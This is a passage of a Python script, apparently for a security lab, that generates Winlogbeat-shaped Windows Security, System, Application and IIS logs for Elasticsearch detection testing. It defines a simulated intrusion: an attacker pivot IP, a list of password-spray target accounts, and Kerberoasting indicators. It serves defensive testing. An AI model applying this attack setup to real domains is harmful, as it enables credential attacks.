#!/usr/bin/env python3
"""
ad_log_generator.py  --  synthetic log generator for the Windows / on-prem AD
side of the lab.

Replaces ad_log_generator_csv.py (the CSV format and its hand-written ingest
pipeline are gone entirely -- see "MAJOR CHANGES" below).

===========================================================================
PRINCIPLE: ZERO GUESSWORK
===========================================================================
Every field name and every value comes from an authoritative source:

  1. Document shape (winlog.*) and the winlog.event_data.* contents per Event
     ID are taken from REAL captured Windows events in Elastic's Winlogbeat
     test corpus:
     https://github.com/elastic/beats/tree/main/x-pack/winlogbeat/module/security/test/testdata/ingest
     (e.g. security-windows2012r2-logon.golden.json for 4624/4625,
      security-windows2019_4688_Process_Created.golden.json for 4688,
      security-windows2016_4728.golden.json for 4728,
      security-windows2012_4768/4769/4771/4776 for Kerberos/NTLM, etc.)

  2. EventData XML field definitions are cross-checked against Microsoft Learn
     Security Auditing, e.g. Event 4624:
     https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4624

  3. winlog.* field types come from the Elastic "system" integration package,
     security data stream:
     packages/system/data_stream/security/fields/winlog.yml
     -> EVERY winlog.event_data.* field is a keyword, so its value MUST be a
        string. winlog.version is a long. event.code is a keyword.

  4. The Event ID -> event.action / event.category / event.type mapping is NOT
     hand-written here. That is the job of Elastic's OFFICIAL pipeline:
     packages/system/data_stream/security/elasticsearch/ingest_pipeline/standard.yml
     The official values it produces (not invented labels) include:
        4624 -> logged-in             (authentication / start)
        4625 -> logon-failed          (authentication / start)
        4634 -> logged-out            (authentication / end)
        4672 -> logged-in-special     (iam / admin)
        4688 -> created-process       (process / start)
        4720 -> added-user-account    (iam / user,creation)
        4728 -> added-member-to-group (iam / group,change)
        4740 -> locked-out-user-account
        4768 -> kerberos-authentication-ticket-requested
        4769 -> kerberos-service-ticket-requested
        4771 -> kerberos-preauth-failed
        4776 -> credential-validated
        4798 -> group-membership-enumerated
        4698 -> scheduled-task-created
        1102 -> audit-log-cleared

===========================================================================
MAJOR CHANGES VS THE CSV VERSION
===========================================================================
The old version wrote a 19-column CSV parsed by a hand-written ingest pipeline
named "ad-csv-pipeline". That was the single biggest source of guesswork: the
column names, their order and their ECS mapping were all invented, and
event.action labels such as "logon-success" / "process-creation" /
"member-added-to-security-group" exist neither in Windows nor in ECS.

This version emits documents shaped exactly like real Winlogbeat output and
sends them to the OFFICIAL integration data stream:
      logs-system.security-<namespace>
That integration's index template installs its own index.default_pipeline, so
documents are parsed by Elastic's OFFICIAL pipeline. The end result is
identical to a genuine Winlogbeat / Elastic Agent deployment, and Elastic's
prebuilt detection rules work on this data too.

Consequence: the "system" and "iis" integration packages MUST be installed in
Fleet. deploy_elastic_assets.py --step packages installs them via the Fleet API.

===========================================================================
LOG SOURCES GENERATED
===========================================================================
  Security channel (AD)  -> logs-system.security-<ns>
        4624 4625 4634 4647 4672 4688 4720 4728 4740
        4768 4769 4771 4776 4798 4698 1102
  System channel         -> logs-system.system-<ns>
        7045 (Service Control Manager: service installed), 7036, 7040, 6005
  Application channel    -> logs-system.application-<ns>
  IIS access log (W3C)   -> logs-iis.access-<ns>

Usage:
  # inspect the documents/lines that would be sent, without sending anything
  python3 ad_log_generator.py --dry-run

  # send to Elasticsearch
  python3 ad_log_generator.py --push \
      --es-host https://elasticsearch.lab.example:9200 --es-api-key <base64_api_key> \
      --namespace seclab --no-verify-tls --days-back 5

  # also save the IIS log as a real W3C file (an Agent file input can tail it)
  python3 ad_log_generator.py --iis-file u_ex.log
"""

import argparse
import base64
import json
import random
import ssl
import urllib.request
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

# A Winlogbeat-shaped document handed to the Bulk API. The winlog.event_data
# values are strings, but the surrounding document mixes types (nested objects,
# the long winlog.version, the tags list), so Any is the honest element type.
Doc = dict[str, Any]
# One winlog.event_data payload: keyword fields, so string values -- except the
# few that Winlogbeat itself emits as arrays (PrivilegeList, NewUACList).
EventData = dict[str, str | list[str] | None]

# --------------------------------------------------------------------------
# Simulation markers.
# Deliberately NOT placed as invented fields inside winlog.event_data (that
# would pollute the namespace of genuine Windows fields). ECS `tags` and
# `labels.*` exist precisely for free-form markers, so they are used instead.
# --------------------------------------------------------------------------
SIM_RUN_ID = uuid.uuid4().hex[:8]
SIM_TAG = "ATTACKSIM-" + SIM_RUN_ID
LAB_TAG = "SECLAB"

# --------------------------------------------------------------------------
# Lab domain identity
# --------------------------------------------------------------------------
DOMAIN_NETBIOS = "CORP"
DOMAIN_DNS = "corp.example"
DOMAIN_SID = "S-1-5-21-1364598762-3204892450-1908714910"

DC_HOST = "DC01"
DC_FQDN = "DC01." + DOMAIN_DNS
WEB_HOST = "WEB-PROD-01"
WEB_FQDN = "WEB-PROD-01." + DOMAIN_DNS
WEB_IP = "10.10.20.15"

# Per-account RID -> builds a SID that stays consistent across events.
# 500 = Administrator, 512 = Domain Admins (group), 513 = Domain Users.
USER_RID = {
    "Administrator": 500,
    "j.smith": 1104,
    "m.jones": 1105,
    "r.brown": 1106,
    "k.taylor": 1107,
    "l.wilson": 1108,
    "helpdesk": 1109,
    "svc-backup": 1110,
    "svc-iis": 1111,
    "svc-sql": 1112,
}
NORMAL_USERS = ["j.smith", "m.jones", "r.brown", "k.taylor",
                "l.wilson", "helpdesk", "svc-backup"]

WORKSTATIONS = ["WS-FIN-01", "WS-FIN-02", "WS-HR-05", "WS-IT-03", "LAPTOP-0231"]

# Attacker pivot: the web server compromised through the perimeter exploit
# (see checkpoint_log_generator.py -- the same IP is used there so Attack
# Discovery can correlate both sources into one incident).
ATTACKER_PIVOT_IP = WEB_IP
SPRAY_USERS = ["administrator", "admin", "svc-backup", "svc-sql",
               "helpdesk", "backupadmin", "sqladmin"]

PROVIDER_SECURITY = "Microsoft-Windows-Security-Auditing"
PROVIDER_SECURITY_GUID = "{54849625-5478-4994-a5ba-3e3b0328c30d}"
PROVIDER_EVENTLOG = "Microsoft-Windows-Eventlog"
PROVIDER_EVENTLOG_GUID = "{fc65ddd8-d6ef-4962-83d5-6e5cfe9ce148}"
PROVIDER_SCM = "Service Control Manager"

_record_id = random.randint(2000000, 9000000)


def _next_record_id() -> str:
    global _record_id
    _record_id += random.randint(1, 40)
    return str(_record_id)


def sid(name: str) -> str:
    """Domain account SID. Machine accounts (trailing $) and system accounts
    are handled separately."""
    if name in ("SYSTEM", "-", ""):
        return "S-1-5-18"
    if name.endswith("$"):
        return DOMAIN_SID + "-" + str(1000 + (abs(hash(name)) % 500))
    rid = USER_RID.get(name)
    if rid is None:
        # An account that does not exist in the directory (e.g. a brute-force
        # attempt): Windows writes S-1-0-0 (NULL SID) in 4625. That is genuine
        # behaviour, not a guess -- see the Winlogbeat 4625 fixture.
        return "S-1-0-0"
    return DOMAIN_SID + "-" + str(rid)


def logon_id() -> str:
    """winlog.event_data.SubjectLogonId / TargetLogonId: lowercase HexInt64."""
    return "0x%x" % random.randint(0x10000, 0xFFFFFFF)


def hex_pid() -> str:
    return "0x%x" % random.randint(0x200, 0x3FFF)


def iso_z(ts: datetime) -> str:
    return ts.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def winlog_doc(ts: datetime, event_id: int, event_data: EventData,
               computer: str = DC_FQDN, outcome: str = "success",
               provider: str = PROVIDER_SECURITY,
               provider_guid: str | None = PROVIDER_SECURITY_GUID,
               channel: str = "Security", task: str | None = None,
               version: int | None = None, message: str | None = None) -> Doc:
    """Build a document shaped exactly like Winlogbeat / Elastic Agent winlog
    input output. Shape reference: the Winlogbeat golden fixtures (see the
    module docstring).

    NOTE: event.action / event.category / event.type are deliberately left
    unset here. Filling them is the official Elastic pipeline's job, which is
    what guarantees the values are correct.
    """
    # winlog.keywords: only the Security channel uses "Audit Success" /
    # "Audit Failure" (those come from audit policy). The System and
    # Application channels use "Classic". winlog.outcome likewise only applies
    # to audit events, so it is not set outside Security.
    is_security = channel == "Security"
    if is_security:
        keywords = ["Audit Success" if outcome == "success" else "Audit Failure"]
    else:
        keywords = ["Classic"]
    doc: Doc = {
        "@timestamp": iso_z(ts),
        "host": {"name": computer},
        "log": {"level": "information"},
        "event": {
            "kind": "event",
            "code": str(event_id),
            "provider": provider,
        },
        "winlog": {
            "channel": channel,
            "event_id": str(event_id),
            "provider_name": provider,
            "computer_name": computer,
            "record_id": _next_record_id(),
            "keywords": keywords,
            "opcode": "Info",
            "level": "information",
            "time_created": iso_z(ts),
            "process": {"pid": random.randint(600, 1200),
                        "thread": {"id": random.randint(800, 6000)}},
            # winlog.event_data.* values MUST be strings (all keyword in winlog.yml)
            "event_data": dict((k, v) for k, v in event_data.items() if v is not None),
        },
        "tags": [LAB_TAG, SIM_TAG],
        "labels": {"sim_run_id": SIM_RUN_ID, "lab_tag": LAB_TAG},
    }
    if is_security:
        doc["event"]["outcome"] = outcome
        doc["winlog"]["outcome"] = outcome
    if provider_guid:
        doc["winlog"]["provider_guid"] = provider_guid
    if task is not None:
        doc["winlog"]["task"] = task
    if version is not None:
        doc["winlog"]["version"] = version   # long, not a string
    if message is not None:
        doc["message"] = message
    return doc


# ==========================================================================
# Security channel -- one builder per Event ID.
# Every key in the event_data dict is the genuine Data Name="..." attribute
# from the Windows event XML.
# ==========================================================================

def ev_4624(ts: datetime, target_user: str, logon_type: int,
            src_ip: str | None = None, workstation: str | None = None,
            auth_package: str = "Kerberos", computer: str = DC_FQDN,
            elevated: bool = False, target_logon_id: str | None = None) -> Doc:
    """4624 An account was successfully logged on.

    Field list: Microsoft Learn event-4624 plus the Winlogbeat fixture.
    Winlogbeat writes ImpersonationLevel / ElevatedToken / VirtualAccount as
    resolved text (%%1833 -> "Impersonation"), not as the raw %% codes.
    """
    return winlog_doc(ts, 4624, {
        "SubjectUserSid": "S-1-5-18",
        "SubjectUserName": computer.split(".")[0] + "$",
        "SubjectDomainName": DOMAIN_NETBIOS,
        "SubjectLogonId": "0x3e7",
        "TargetUserSid": sid(target_user),
        "TargetUserName": target_user,
        "TargetDomainName": DOMAIN_NETBIOS,
        "TargetLogonId": target_logon_id or logon_id(),
        "LogonType": str(logon_type),
        "LogonProcessName": "Kerberos" if auth_package == "Kerberos" else "NtLmSsp ",
        "AuthenticationPackageName": auth_package,
        "WorkstationName": workstation or "-",
        "LogonGuid": "{00000000-0000-0000-0000-000000000000}",
        "TransmittedServices": "-",
        "LmPackageName": "-",
        "KeyLength": "0",
        "ProcessId": "0x0",
        "ProcessName": "-",
        "IpAddress": src_ip or "-",
        "IpPort": str(random.randint(49152, 65535)) if src_ip else "-",
        "ImpersonationLevel": "Impersonation",
        "RestrictedAdminMode": "-",
        "TargetOutboundUserName": "-",
        "TargetOutboundDomainName": "-",
        "VirtualAccount": "No",
        "TargetLinkedLogonId": "0x0",
        "ElevatedToken": "Yes" if elevated else "No",
    }, computer=computer, outcome="success", task="Logon", version=2)


def ev_4625(ts: datetime, target_user: str, logon_type: int,
            src_ip: str | None = None, workstation: str | None = None,
            sub_status: str = "0xc000006a", computer: str = DC_FQDN) -> Doc:
    """4625 An account failed to log on.

    Status / SubStatus are genuine NTSTATUS codes:
      0xC000006D STATUS_LOGON_FAILURE (the top-level Status)
      0xC0000064 no such user          0xC000006A bad password
      0xC0000234 account locked out    0xC0000072 account disabled
    Winlogbeat writes FailureReason as text resolved from the %%23xx codes.
    """
    reason = {
        "0xc0000064": "Unknown user name or bad password.",
        "0xc000006a": "Unknown user name or bad password.",
        "0xc0000234": "Account locked out.",
        "0xc0000072": "Account currently disabled.",
    }.get(sub_status, "Unknown user name or bad password.")
    status = "0xc0000234" if sub_status == "0xc0000234" else "0xc000006d"
    return winlog_doc(ts, 4625, {
        "SubjectUserSid": "S-1-5-18",
        "SubjectUserName": "-",
        "SubjectDomainName": "-",
        "SubjectLogonId": "0x0",
        "TargetUserSid": "S-1-0-0",
        "TargetUserName": target_user,
        "TargetDomainName": DOMAIN_NETBIOS,
        "Status": status,
        "FailureReason": reason,
        "SubStatus": sub_status,
        "LogonType": str(logon_type),
        "LogonProcessName": "NtLmSsp ",
        "AuthenticationPackageName": "NTLM",
        "WorkstationName": workstation or "-",
        "TransmittedServices": "-",
        "LmPackageName": "-",
        "KeyLength": "0",
        "ProcessId": "0x0",
        "ProcessName": "-",
        "IpAddress": src_ip or "-",
        "IpPort": str(random.randint(49152, 65535)) if src_ip else "-",
    }, computer=computer, outcome="failure", task="Logon")


def ev_4634(ts: datetime, target_user: str, logon_type: int,
            computer: str = DC_FQDN,
            target_logon_id: str | None = None) -> Doc:
    """4634 An account was logged off."""
    return winlog_doc(ts, 4634, {
        "TargetUserSid": sid(target_user),
        "TargetUserName": target_user,
        "TargetDomainName": DOMAIN_NETBIOS,
        "TargetLogonId": target_logon_id or logon_id(),
        "LogonType": str(logon_type),
    }, computer=computer, outcome="success", task="Logoff")


def ev_4647(ts: datetime, target_user: str, computer: str = DC_FQDN) -> Doc:
    """4647 User initiated logoff."""
    return winlog_doc(ts, 4647, {
        "TargetUserSid": sid(target_user),
        "TargetUserName": target_user,
        "TargetDomainName": DOMAIN_NETBIOS,
        "TargetLogonId": logon_id(),
    }, computer=computer, outcome="success", task="Logoff")


# PrivilegeList in 4672 is sent as a space-separated string. Elastic's official
# pipeline splits it into an array (a split processor, separator "\s+", applied
# only to events 4672/4673/4674/4704/4705/4741/4742/4743/4659). This privilege
# list is exactly the one in the Winlogbeat fixture
# security-windows2016-4672.golden.json.
PRIVILEGES_ADMIN = (
    "SeSecurityPrivilege SeTakeOwnershipPrivilege SeLoadDriverPrivilege "
    "SeBackupPrivilege SeRestorePrivilege SeDebugPrivilege "
    "SeSystemEnvironmentPrivilege SeImpersonatePrivilege "
    "SeDelegateSessionUserImpersonatePrivilege"
)


def ev_4672(ts: datetime, subject_user: str, computer: str = DC_FQDN,
            subject_logon_id: str | None = None) -> Doc:
    """4672 Special privileges assigned to new logon."""
    return winlog_doc(ts, 4672, {
        "SubjectUserSid": sid(subject_user),
        "SubjectUserName": subject_user,
        "SubjectDomainName": DOMAIN_NETBIOS,
        "SubjectLogonId": subject_logon_id or logon_id(),
        "PrivilegeList": PRIVILEGES_ADMIN,
    }, computer=computer, outcome="success", task="Special Logon")


def ev_4688(ts: datetime, subject_user: str, new_process: str,
            command_line: str, parent_process: str, computer: str = WEB_FQDN,
            elevation: str = "TokenElevationTypeFull (2)") -> Doc:
    """4688 A new process has been created.

    NewProcessName / ParentProcessName / NewProcessId are consumed by the
    official pipeline and become process.executable / process.parent.executable
    / process.pid. CommandLine is only populated when the GPO "Include command
    line in process creation events" is enabled -- that is genuine Windows
    behaviour, not an assumption.
    """
    return winlog_doc(ts, 4688, {
        "SubjectUserSid": sid(subject_user),
        "SubjectUserName": subject_user,
        "SubjectDomainName": DOMAIN_NETBIOS,
        "SubjectLogonId": logon_id(),
        "NewProcessId": hex_pid(),
        "NewProcessName": new_process,
        "TokenElevationType": elevation,
        "ProcessId": hex_pid(),
        "CommandLine": command_line,
        "TargetUserSid": "S-1-0-0",
        "TargetUserName": "-",
        "TargetDomainName": "-",
        "TargetLogonId": "0x0",
        "ParentProcessName": parent_process,
        "MandatoryLabel": "S-1-16-12288",
    }, computer=computer, outcome="success", task="Process Creation", version=2)


def ev_4720(ts: datetime, subject_user: str, new_account: str,
            computer: str = DC_FQDN) -> Doc:
    """4720 A user account was created.

    The field set follows the fixture security-windows2016_4720_Account_Created.
    NewUACList is an array (Winlogbeat splits the UAC flags).
    """
    return winlog_doc(ts, 4720, {
        "SubjectUserSid": sid(subject_user),
        "SubjectUserName": subject_user,
        "SubjectDomainName": DOMAIN_NETBIOS,
        "SubjectLogonId": logon_id(),
        "TargetUserSid": DOMAIN_SID + "-1205",
        "TargetUserName": new_account,
        "TargetDomainName": DOMAIN_NETBIOS,
        "SamAccountName": new_account,
        "DisplayName": "<value not set>",
        "UserPrincipalName": "-",
        "HomeDirectory": "<value not set>",
        "HomePath": "<value not set>",
        "ScriptPath": "<value not set>",
        "ProfilePath": "<value not set>",
        "UserWorkstations": "<value not set>",
        "PasswordLastSet": "<never>",
        "AccountExpires": "<never>",
        "PrimaryGroupId": "513",
        "AllowedToDelegateTo": "-",
        "OldUacValue": "0x0",
        "NewUacValue": "0x15",
        "NewUACList": ["USER_NORMAL_ACCOUNT", "USER_ACCOUNT_DISABLED",
                       "USER_PASSWORD_NOT_REQUIRED"],
        "SidHistory": "-",
        "LogonHours": "All",
        "PrivilegeList": "-",
    }, computer=computer, outcome="success", task="User Account Management")


def ev_4728(ts: datetime, subject_user: str, group_name: str, member_dn: str,
            member_sid: str, group_rid: int = 512,
            computer: str = DC_FQDN) -> Doc:
    """4728 A member was added to a security-enabled GLOBAL group.

    IMPORTANT: in 4728 the TargetUserName field holds the GROUP NAME, not a
    user name. That is genuine Microsoft convention -- confirmed by the fixture
    security-windows2016_4728.golden.json (TargetUserName: "test_group2").
    "Domain Admins" is a global group, so 4728 is the correct event
    (4732 is for local groups).
    """
    return winlog_doc(ts, 4728, {
        "MemberName": member_dn,
        "MemberSid": member_sid,
        "TargetUserName": group_name,
        "TargetDomainName": DOMAIN_NETBIOS,
        "TargetSid": DOMAIN_SID + "-" + str(group_rid),
        "SubjectUserSid": sid(subject_user),
        "SubjectUserName": subject_user,
        "SubjectDomainName": DOMAIN_NETBIOS,
        "SubjectLogonId": logon_id(),
        "PrivilegeList": "-",
    }, computer=computer, outcome="success", task="Security Group Management")


def ev_4740(ts: datetime, locked_account: str, caller_computer: str,
            computer: str = DC_FQDN) -> Doc:
    """4740 A user account was locked out."""
    return winlog_doc(ts, 4740, {
        "TargetUserName": locked_account,
        "TargetDomainName": caller_computer,
        "TargetSid": sid(locked_account),
        "SubjectUserSid": "S-1-5-18",
        "SubjectUserName": computer.split(".")[0] + "$",
        "SubjectDomainName": DOMAIN_NETBIOS,
        "SubjectLogonId": "0x3e7",
    }, computer=computer, outcome="success", task="User Account Management")


def ev_4768(ts: datetime, target_user: str, src_ip: str, status: str = "0x0",
            computer: str = DC_FQDN) -> Doc:
    """4768 A Kerberos authentication ticket (TGT) was requested.

    Status is the KDC result code. Elastic's official pipeline derives
    StatusDescription (0x0 KDC_ERR_NONE, 0x6 KDC_ERR_C_PRINCIPAL_UNKNOWN,
    0x12 KDC_ERR_CLIENT_REVOKED, 0x18 KDC_ERR_PREAUTH_FAILED),
    TicketOptionsDescription and TicketEncryptionTypeDescription -- so those
    must NOT be sent from here.
    """
    ok = status == "0x0"
    return winlog_doc(ts, 4768, {
        "TargetUserName": target_user,
        "TargetDomainName": DOMAIN_DNS.upper(),
        "TargetSid": sid(target_user),
        "ServiceName": "krbtgt",
        "ServiceSid": DOMAIN_SID + "-502",
        "TicketOptions": "0x40810010",
        "Status": status,
        "TicketEncryptionType": "0x12" if ok else "0xffffffff",
        "PreAuthType": "2" if ok else "0",
        "IpAddress": src_ip,
        "IpPort": str(random.randint(49152, 65535)),
    }, computer=computer, outcome="success" if ok else "failure",
        task="Kerberos Authentication Service")


def ev_4769(ts: datetime, target_user: str, service_name: str, src_ip: str,
            weak_crypto: bool = False, status: str = "0x0",
            computer: str = DC_FQDN) -> Doc:
    """4769 A Kerberos service ticket was requested.

    TicketEncryptionType 0x17 (RC4-HMAC) on a service-account SPN ticket
    request is the classic Kerberoasting pattern; 0x12
    (AES256-CTS-HMAC-SHA1-96) is the normal one. Those encryption codes come
    from the official map in Elastic's pipeline, not from guesswork.
    """
    ok = status == "0x0"
    return winlog_doc(ts, 4769, {
        "TargetUserName": target_user + "@" + DOMAIN_DNS.upper(),
        "TargetDomainName": DOMAIN_DNS.upper(),
        "ServiceName": service_name,
        "ServiceSid": DOMAIN_SID + "-" + str(USER_RID.get(service_name.rstrip("$"), 1110)),
        "TicketOptions": "0x40810000",
        "TicketEncryptionType": "0x17" if weak_crypto else "0x12",
        "IpAddress": src_ip,
        "IpPort": str(random.randint(49152, 65535)),
        "Status": status,
        "LogonGuid": "{" + str(uuid.uuid4()).upper() + "}",
        "TransmittedServices": "-",
    }, computer=computer, outcome="success" if ok else "failure",
        task="Kerberos Service Ticket Operations")


def ev_4771(ts: datetime, target_user: str, src_ip: str,
            status: str = "0x18", computer: str = DC_FQDN) -> Doc:
    """4771 Kerberos pre-authentication failed.

    0x18 KDC_ERR_PREAUTH_FAILED means a wrong password -- this is the real
    signal of Kerberos brute forcing against a DC (4625 is the NTLM path, a
    different protocol entirely).
    """
    return winlog_doc(ts, 4771, {
        "TargetUserName": target_user,
        "TargetSid": sid(target_user),
        "ServiceName": "krbtgt/" + DOMAIN_DNS,
        "TicketOptions": "0x40810010",
        "Status": status,
        "PreAuthType": "0",
        "IpAddress": src_ip,
        "IpPort": str(random.randint(49152, 65535)),
    }, computer=computer, outcome="failure", task="Kerberos Authentication Service")


def ev_4776(ts: datetime, target_user: str, workstation: str,
            status: str = "0x0", computer: str = DC_FQDN) -> Doc:
    """4776 The domain controller attempted to validate the credentials for an
    account. This is the NTLM path. Status 0xC000006A = bad password,
    0xC0000064 = no such user. PackageName matches the Winlogbeat fixture.
    """
    ok = status == "0x0"
    return winlog_doc(ts, 4776, {
        "PackageName": "MICROSOFT_AUTHENTICATION_PACKAGE_V1_0",
        "TargetUserName": target_user,
        "Workstation": workstation,
        "Status": status,
    }, computer=computer, outcome="success" if ok else "failure",
        task="Credential Validation")


def ev_4798(ts: datetime, subject_user: str, target_user: str,
            caller_process: str, computer: str = DC_FQDN) -> Doc:
    """4798 A user's local group membership was enumerated.
    Produced by enumeration tooling (net.exe, BloodHound collectors, ...)."""
    return winlog_doc(ts, 4798, {
        "SubjectUserSid": sid(subject_user),
        "SubjectUserName": subject_user,
        "SubjectDomainName": DOMAIN_NETBIOS,
        "SubjectLogonId": logon_id(),
        "TargetUserName": target_user,
        "TargetDomainName": DOMAIN_NETBIOS,
        "TargetSid": sid(target_user),
        "CallerProcessId": hex_pid(),
        "CallerProcessName": caller_process,
    }, computer=computer, outcome="success", task="User Account Management")


TASK_XML_TEMPLATE = (
    '<?xml version="1.0" encoding="UTF-16"?>\n'
    '<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">\n'
    "  <RegistrationInfo>\n    <Author>{author}</Author>\n  </RegistrationInfo>\n"
    "  <Triggers>\n    <LogonTrigger>\n      <Enabled>true</Enabled>\n"
    "    </LogonTrigger>\n  </Triggers>\n"
    '  <Principals>\n    <Principal id="Author">\n'
    "      <UserId>S-1-5-18</UserId>\n      <RunLevel>HighestAvailable</RunLevel>\n"
    "    </Principal>\n  </Principals>\n"
    '  <Actions Context="Author">\n    <Exec>\n      <Command>{command}</Command>\n'
    "      <Arguments>{arguments}</Arguments>\n    </Exec>\n  </Actions>\n</Task>"
)


def ev_4698(ts: datetime, subject_user: str, task_name: str, command: str,
            arguments: str, computer: str = WEB_FQDN) -> Doc:
    """4698 A scheduled task was created.

    TaskContent carries the task definition XML -- Elastic's official pipeline
    parses it into winlog.scheduled_task.* (see scheduled_task.yml in the
    system package).
    """
    return winlog_doc(ts, 4698, {
        "SubjectUserSid": sid(subject_user),
        "SubjectUserName": subject_user,
        "SubjectDomainName": DOMAIN_NETBIOS,
        "SubjectLogonId": logon_id(),
        "TaskName": task_name,
        "TaskContent": TASK_XML_TEMPLATE.format(
            author=DOMAIN_NETBIOS + "\\" + subject_user,
            command=command, arguments=arguments),
    }, computer=computer, outcome="success", task="Other Object Access Events")


def ev_1102(ts: datetime, subject_user: str, computer: str = DC_FQDN) -> Doc:
    """1102 The audit log was cleared.

    Its provider is Microsoft-Windows-Eventlog (NOT Security-Auditing) --
    confirmed by the 1102.golden.json fixture. The official pipeline only runs
    for those two providers, so the value has to be exact.
    The details live in UserData, not EventData (also per the fixture).
    """
    doc = winlog_doc(ts, 1102, {}, computer=computer, outcome="success",
                     provider=PROVIDER_EVENTLOG,
                     provider_guid=PROVIDER_EVENTLOG_GUID,
                     task="Log clear")
    doc["winlog"]["user_data"] = {
        "xml_name": "LogFileCleared",
        "SubjectUserSid": sid(subject_user),
        "SubjectUserName": subject_user,
        "SubjectDomainName": DOMAIN_NETBIOS,
        "SubjectLogonId": logon_id(),
    }
    return doc


# ==========================================================================
# System channel (winlogbeat "system") -> logs-system.system-<ns>
# Elastic's system.system pipeline is pass-through only, so the document shape
# has to be correct at the source. The 7045 EventData fields (ServiceName /
# ImagePath / ServiceType / StartType / AccountName) are the genuine Service
# Control Manager fields.
# ==========================================================================

def ev_7045(ts: datetime, service_name: str, image_path: str,
            account: str = "LocalSystem", start_type: str = "auto start",
            computer: str = WEB_FQDN) -> Doc:
    """7045 A service was installed in the system (Service Control Manager)."""
    return winlog_doc(ts, 7045, {
        "ServiceName": service_name,
        "ImagePath": image_path,
        "ServiceType": "user mode service",
        "StartType": start_type,
        "AccountName": account,
    }, computer=computer, outcome="success", channel="System",
        provider=PROVIDER_SCM, provider_guid=None,
        message="A service was installed in the system.")


def ev_7036(ts: datetime, service_name: str, state: str,
            computer: str = DC_FQDN) -> Doc:
    """7036 The <service> service entered the <state> state."""
    return winlog_doc(ts, 7036, {
        "param1": service_name,
        "param2": state,
    }, computer=computer, outcome="success", channel="System",
        provider=PROVIDER_SCM, provider_guid=None,
        message="The " + service_name + " service entered the " + state + " state.")


def ev_7040(ts: datetime, service_name: str, old_mode: str, new_mode: str,
            computer: str = DC_FQDN) -> Doc:
    """7040 The start type of the <service> service was changed."""
    return winlog_doc(ts, 7040, {
        "param1": service_name,
        "param2": old_mode,
        "param3": new_mode,
        "param4": service_name,
    }, computer=computer, outcome="success", channel="System",
        provider=PROVIDER_SCM, provider_guid=None,
        message="The start type of the " + service_name +
                " service was changed from " + old_mode + " to " + new_mode + ".")


def ev_6005(ts: datetime, computer: str = DC_FQDN) -> Doc:
    """6005 The Event log service was started (EventLog provider)."""
    return winlog_doc(ts, 6005, {}, computer=computer, outcome="success",
                      channel="System", provider="EventLog", provider_guid=None,
                      message="The Event log service was started.")


# ==========================================================================
# Application channel -> logs-system.application-<ns>
# ==========================================================================

def ev_application(ts: datetime, provider: str, event_id: int, level: str,
                   msg: str, computer: str = WEB_FQDN,
                   event_data: EventData | None = None) -> Doc:
    doc = winlog_doc(ts, event_id, event_data or {}, computer=computer,
                     channel="Application", provider=provider,
                     provider_guid=None, message=msg)
    doc["log"]["level"] = level
    doc["winlog"]["level"] = level
    return doc


APP_NOISE = [
    ("MSSQLSERVER", 17137, "information",
     "Starting up database 'appdb_prod'."),
    (".NET Runtime", 1026, "error",
     "Application: w3wp.exe\nFramework Version: v4.0.30319\n"
     "Description: The process was terminated due to an unhandled exception."),
    ("Windows Error Reporting", 1001, "information",
     "Fault bucket 1234567890, type 5\nEvent Name: APPCRASH"),
    ("MSExchange Common", 106, "warning",
     "Performance counter updating error."),
    ("ESENT", 916, "information",
     "svchost (1234) Instance: The database engine is initiating recovery steps."),
]


# ==========================================================================
# IIS access log -- W3C Extended Log File Format
# --------------------------------------------------------------------------
# Field order = the IIS 7+ default selection (confirmed against Microsoft Learn
# "Configure Logging in IIS" and against the official grok of the Elastic "iis"
# integration package, access data stream):
#
#   date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username
#   c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status
#   time-taken
#
# Genuine W3C/IIS formatting rules (not assumptions):
#   - times are always UTC, separated by a space: "2018-01-01 08:09:10"
#   - empty fields are written as "-"
#   - spaces in User-Agent / Referer become "+" (space is the field separator)
#   - the file starts with #Software / #Version / #Date / #Fields headers
# ==========================================================================

IIS_FIELDS = ("date time s-ip cs-method cs-uri-stem cs-uri-query s-port "
              "cs-username c-ip cs(User-Agent) cs(Referer) sc-status "
              "sc-substatus sc-win32-status time-taken")


def iis_escape(value: str | None) -> str:
    """IIS replaces spaces with '+' in fields that may contain spaces."""
    if value is None or value == "":
        return "-"
    return str(value).replace(" ", "+")


def iis_line(ts: datetime, method: str, uri_stem: str, uri_query: str,
             c_ip: str, user_agent: str | None, referer: str | None,
             status: int, substatus: int = 0, win32_status: int = 0,
             time_taken: int | None = None, username: str | None = None,
             s_ip: str = WEB_IP, s_port: int = 443) -> str:
    return " ".join([
        ts.astimezone(timezone.utc).strftime("%Y-%m-%d %H:%M:%S"),
        s_ip,
        method,
        uri_stem,
        uri_query if uri_query else "-",
        str(s_port),
        username if username else "-",
        c_ip,
        iis_escape(user_agent),
        iis_escape(referer),
        str(status),
        str(substatus),
        str(win32_status),
        str(time_taken if time_taken is not None else random.randint(2, 900)),
    ])


IIS_PATHS = [
    ("/", ""),
    ("/Default.aspx", ""),
    ("/app/dashboard.aspx", ""),
    ("/app/search.aspx", "q=report"),
    ("/app/report_export.aspx", "id=1023"),
    ("/app/profile.aspx", "uid=88"),
    ("/api/v1/status", ""),
    ("/Login.aspx", "ReturnUrl=%2fapp%2fdashboard.aspx"),
    ("/Content/site.css", ""),
    ("/Scripts/jquery-3.6.0.min.js", ""),
    ("/favicon.ico", ""),
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
]


# ==========================================================================
# Diurnal shape -- the baseline the ML jobs learn "normal" from
# ==========================================================================

def hourly_weight(hour: int) -> float:
    if 8 <= hour <= 18:
        return 1.0
    if 19 <= hour <= 22 or 6 <= hour < 8:
        return 0.3
    return 0.05


def spread_over_day(day_start: datetime, target_count: int) -> list[datetime]:
    """Produce exactly `target_count` timestamps across one day, with the hour
